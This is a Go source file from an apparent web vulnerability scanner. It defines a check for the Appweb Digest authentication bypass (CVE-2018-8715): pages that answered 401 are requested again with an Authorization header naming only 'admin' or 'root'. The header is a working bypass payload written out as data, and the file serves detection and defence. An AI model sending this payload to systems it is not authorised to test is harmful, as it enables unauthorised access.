package apps

import (
	"context"
	"net/http"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DigestBypass{}) }

const ruleDigestBypass = "app.digest-auth-bypass" //nolint:gosec // a rule ID, not a credential

// digestUsers are user names a Digest header names; the server must know
// one for the flaw to show.
var digestUsers = []string{"admin", "root"}

// DigestBypass checks HTTP Digest authentication that lets a request
// through on an Authorization header naming a user and nothing else (no
// response, nonce, or realm): Embedthis Appweb before 7.0.3 does, for its
// digest and form authentication (CVE-2018-8715), and Appweb names itself
// nowhere, so the check runs wherever a page asks for Digest credentials.
//
// For a page that answered 401 with a Digest challenge (a few), it asks
// again with Authorization: Digest username=<admin, root>: served (200)
// is the finding. GET requests only; a session the server opens isn't
// used. Validated on Appweb 7.0.1 with digest and with basic
// authentication in test/labs/appweb.
type DigestBypass struct{}

func (DigestBypass) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.digest-bypass",
		Name: "Digest authentication bypassed by a bare user name (CVE-2018-8715)",
		Description: "Asks pages that answered 401 with a Digest challenge again with Authorization: Digest " +
			"username=admin (and root), nothing else: served means the credentials aren't checked. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "auth", "appweb"},
		Rules:         []string{ruleDigestBypass},
	}
}

func (DigestBypass) Run(ctx context.Context, env *engine.Env) error {
	var guarded []*httpx.Exchange
	seen := map[string]bool{}
	all := append(facts.SortedPages(env.KB), env.HTTP.Refused()...)
	for _, ex := range all {
		u := ex.Request.URL.String()
		if len(guarded) >= 3 || seen[u] || ex.Response.StatusCode != http.StatusUnauthorized || ex.Request.Method != http.MethodGet ||
			!strings.HasPrefix(strings.ToLower(ex.Response.Header.Get("WWW-Authenticate")), "digest") {
			continue
		}
		seen[u] = true
		guarded = append(guarded, ex)
	}
	for _, g := range guarded {
		for _, user := range digestUsers {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, g.Request.URL.String(), nil)
			if err != nil {
				return nil
			}
			hdr := "Digest username=" + user
			req.Header.Set("Authorization", hdr)
			ex, err := env.HTTP.Do(req)
			if err != nil || ex.Response.StatusCode != http.StatusOK {
				continue
			}
			ev := ex.Evidence()
			ev.Payload = "Authorization: " + hdr
			ev.Highlight = strconv.Itoa(ex.Response.StatusCode)
			ev.Related = append(ev.Related, g.Exchange("Without credentials: a Digest challenge"))
			ev.Data = map[string]string{"user": user, "shown": "served (200) with a Digest header naming " + user +
				" and nothing else; without it, 401 and a Digest challenge"}
			env.Emit(finding.Finding{RuleID: ruleDigestBypass, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: g.Request.URL.String(), Method: http.MethodGet, Parameter: "Authorization", ParameterIn: "header"},
				Evidence: ev})
			return nil
		}
	}
	return nil
}
